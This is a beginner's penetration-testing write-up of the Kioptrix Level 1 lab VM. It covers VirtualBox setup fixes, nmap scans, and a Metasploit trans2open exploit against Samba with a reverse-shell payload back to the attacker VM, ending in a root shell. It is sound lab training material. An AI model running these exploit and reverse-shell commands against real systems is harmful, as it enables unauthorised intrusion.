# Kioptrix Level 1 — Penetration Testing Write-up

Kioptrix Level 1 is a deliberately vulnerable Linux VM from VulnHub, built for beginner penetration testing practice. It runs an old Red Hat-based Linux install with outdated services (Apache 1.3.20, Samba 2.2.x, OpenSSH 2.9p2), each with known public exploits. The goal was to gain root access starting from nothing but the `.vmdk` disk file.

## Lab Setup
- Provided: Kioptrix Level 1 `.vmdk` disk file
- Hypervisor: Oracle VirtualBox
- Attacker machine: Lubuntu VM (hostname `hackdesk`), with Nmap and Metasploit installed

### Importing Kioptrix
VirtualBox placed the disk on a SATA controller by default, which caused a kernel panic on boot (`hda: driver not present`, `Kernel panic: No init found`) — Kioptrix's old kernel only supports IDE controllers.

**Fix:** VM Settings → Storage → detach the disk from SATA, reattach under IDE Controller instead.

**Second fix:** Still panicked after the IDE fix, until I disabled I/O APIC: Settings → System → Motherboard → unchecked *Enable I/O APIC*. After this it booted cleanly.

### Networking
Both VMs set to the same Host-only Adapter, so they can reach each other on an isolated subnet (never bridge a vulnerable VM onto a real network).

## Reconnaissance

**Host discovery:**
```
sudo nmap -sn 192.168.56.0/24
```
Found attacker at 192.168.56.102, target at 192.168.56.101.

**Port and service scan:**
```
sudo nmap -sV -p- 192.168.56.101
```

| Port | Service | Version |
|---|---|---|
| 22/tcp | ssh | OpenSSH 2.9p2 (protocol 1.99) |
| 80/tcp | http | Apache httpd 1.3.20 (Unix) mod_ssl/2.8.4 |
| 111/tcp | rpcbind | 2 (RPC #100000) |
| 139/tcp | netbios-ssn | Samba smbd (workgroup: MYGROUP) |
| 443/tcp | ssl/https | Apache/1.3.20 mod_ssl/2.8.4 OpenSSL |
| 32768/tcp | status | 1 (RPC #100024) |

Two classic attack paths stood out: Apache mod_ssl 2.8.4 (CVE-2002-0082, "OpenFuck") and Samba smbd (CVE-2003-0201, trans2open). This write-up follows the Samba route.

## Enumeration
```
nmap -p139,445 --script smb-os-discovery,smb-protocols 192.168.56.101
```
Port 139 open, port 445 closed — confirms an old-style SMB service (NetBIOS only), consistent with Samba 2.2.x. `smbclient -L` failed since this version doesn't support modern SMB-over-445.

Based on the Apache/Samba combination and known CVEs for this box, the Samba service was identified as vulnerable to the trans2open buffer overflow (CVE-2003-0201).

## Exploitation

**Module selection:**
```
msfconsole -q
search trans2open
```
Selected `exploit/linux/samba/trans2open` (matches target OS: Linux x86).

**First attempt (failed):**
```
use exploit/linux/samba/trans2open
set RHOSTS 192.168.56.101
exploit
```
Default payload (Meterpreter reverse TCP) brute-forces the stack return address — sessions briefly opened then died before a usable shell was established.

**The fix — switch payload:**
```
use exploit/linux/samba/trans2open
set RHOSTS 192.168.56.101
set payload linux/x86/shell_reverse_tcp
set LHOST 192.168.56.102
set LPORT 4444
exploit
```
This time it worked within seconds — multiple stable shell sessions opened.

## Post-Exploitation / Proof of Root
```
whoami
root
id
uid=0(root) gid=0(root) groups=99(nobody)
hostname
kioptrix.level1
```
Full root access, no privilege escalation needed.

## Lessons Learned
- Old CVEs on outdated services are often the fastest way in — always check service versions first.
- The default Metasploit payload isn't always the right one; switching to a lighter raw shell payload fixed an exploit that kept failing.
- Lab setup issues (disk controller type, I/O APIC) are common with old VMs and worth troubleshooting rather than giving up on.
